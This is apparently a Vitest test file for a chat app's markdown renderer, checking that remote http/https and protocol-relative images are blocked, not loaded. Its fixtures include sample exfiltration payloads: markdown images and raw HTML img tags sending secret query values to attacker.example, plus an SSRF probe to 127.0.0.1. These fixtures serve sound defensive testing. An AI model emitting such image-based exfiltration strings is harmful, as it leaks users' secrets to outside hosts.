// @vitest-environment happy-dom
import { cleanup, render, screen } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  classifyRemoteChatImageUrl,
  classifyRemoteImageRefBlock
} from '../../../../../../shared/native-chat/media/remote-chat-image-url'
import { NativeChatMarkdown } from '../../markdown/NativeChatMarkdown'
import { NativeChatMarkdownImageOwnerContext } from './native-chat-markdown-image-owner'
import { NativeChatImageAttachments } from './NativeChatImageAttachments'
import { resetLocalImageCacheState } from '@/components/editor/document-images/local-image-src-cache'

const OWNER = { fileLinkContext: null, runtimeContext: null, isVisible: true, sessionId: 'session' }
const DATA_GIF = 'data:image/gif;base64,R0lGODlhAQABAAAAACw='

beforeEach(() => {
  vi.stubGlobal(
    'IntersectionObserver',
    class {
      constructor(private readonly callback: IntersectionObserverCallback) {}
      observe(target: Element) {
        this.callback(
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests only inspect isIntersecting and target.
          [{ isIntersecting: true, target } as IntersectionObserverEntry],
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests never read the observer argument.
          this as unknown as IntersectionObserver
        )
      }
      unobserve() {}
      disconnect() {}
    }
  )
})

afterEach(() => {
  cleanup()
  resetLocalImageCacheState()
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

describe('classifyRemoteChatImageUrl', () => {
  it('normalizes https, http, protocol-relative, and IDN hosts while excluding local and inline schemes', () => {
    expect(classifyRemoteChatImageUrl('https://bücher.example/p.png?token=secret')).toEqual({
      kind: 'https',
      url: 'https://xn--bcher-kva.example/p.png?token=secret',
      displayHost: 'xn--bcher-kva.example'
    })
    expect(classifyRemoteChatImageUrl('http://127.0.0.1:9999/p.png?k=1')).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:9999/p.png?k=1',
      displayHost: '127.0.0.1:9999'
    })
    expect(classifyRemoteChatImageUrl('//attacker.example/x.png?d=1')).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteChatImageUrl(DATA_GIF)).toBeNull()
    expect(classifyRemoteChatImageUrl('blob:https://example.invalid/1')).toBeNull()
    expect(classifyRemoteChatImageUrl('orca-media://local/1')).toBeNull()
    expect(
      classifyRemoteChatImageUrl(
        'orca-jira-image://attachment/00000000-0000-0000-0000-000000000000'
      )
    ).toBeNull()
    expect(classifyRemoteChatImageUrl('/tmp/shot.png')).toBeNull()
    expect(classifyRemoteImageRefBlock({ path: 'HTTPS://attacker.example/x.png?d=1' })).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteImageRefBlock({ path: '//server/share/local.png' })).toBeNull()
    expect(
      classifyRemoteImageRefBlock({ url: '   ', path: 'http://127.0.0.1:8080/a.png' })
    ).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:8080/a.png',
      displayHost: '127.0.0.1:8080'
    })
  })
})

describe('NativeChatMarkdown remote image gate', () => {
  it.each(['document', undefined] as const)(
    'never renders or offers to load a remote https or http image in %s variant',
    (variant) => {
      const content = [
        '![Status badge](https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE)',
        '<img src="https://raw-html.example/p.png?leak=1" alt="Raw" />',
        '![Local probe](http://127.0.0.1:9999/ssrf.png?k=secret)'
      ].join('\n\n')
      const { container } = render(
        <NativeChatMarkdownImageOwnerContext value={OWNER}>
          <NativeChatMarkdown content={content} variant={variant} streaming />
        </NativeChatMarkdownImageOwnerContext>
      )

      expect(container.querySelectorAll('img')).toHaveLength(0)
      expect(container.textContent).not.toContain('TOP_SECRET_VALUE')
      expect(container.textContent).toContain('attacker.example')
      expect(container.textContent).toContain('raw-html.example')
      expect(container.textContent).toContain('127.0.0.1:9999')
      expect(screen.queryByRole('button', { name: 'Load image' })).toBeNull()
      expect(screen.getAllByRole('link', { name: 'Open in browser' })).toHaveLength(3)
    }
  )

  it('still renders inline data: and orca-jira-image: images directly without a gate', () => {
    const jiraUrl = 'orca-jira-image://attachment/00000000-0000-0000-0000-000000000001'
    const { container } = render(
      <NativeChatMarkdownImageOwnerContext value={OWNER}>
        <NativeChatMarkdown
          content={`![Inline](${DATA_GIF})\n\n![Jira](${jiraUrl})`}
          variant="document"
        />
      </NativeChatMarkdownImageOwnerContext>
    )
    expect(screen.queryByRole('link', { name: 'Open in browser' })).toBeNull()
    expect(container.querySelectorAll('img')).toHaveLength(2)
  })

  it('keeps remote image-ref blocks in both url and path out of the page', () => {
    const { container } = render(
      <NativeChatImageAttachments
        blocks={[
          { type: 'image-ref', url: DATA_GIF, alt: 'inline.gif' },
          {
            type: 'image-ref',
            path: 'HTTPS://attacker.example/from-path.png?d=secret',
            alt: 'from-path.png'
          },
          {
            type: 'image-ref',
            url: '//cdn.example/proto-rel.png',
            alt: 'proto-rel.png'
          }
        ]}
        runtimeContext={null}
        enablePreview
      />
    )
    expect(container.querySelectorAll('img')).toHaveLength(1)
    expect(container.querySelector('img')?.getAttribute('src')).toBe(DATA_GIF)
    expect(screen.queryByRole('button', { name: 'Load image' })).toBeNull()
    expect(screen.queryByRole('button', { name: 'View image: proto-rel.png' })).toBeNull()
    expect(container.textContent).not.toContain('d=secret')
    expect(container.textContent).toContain('cdn.example')
  })
})
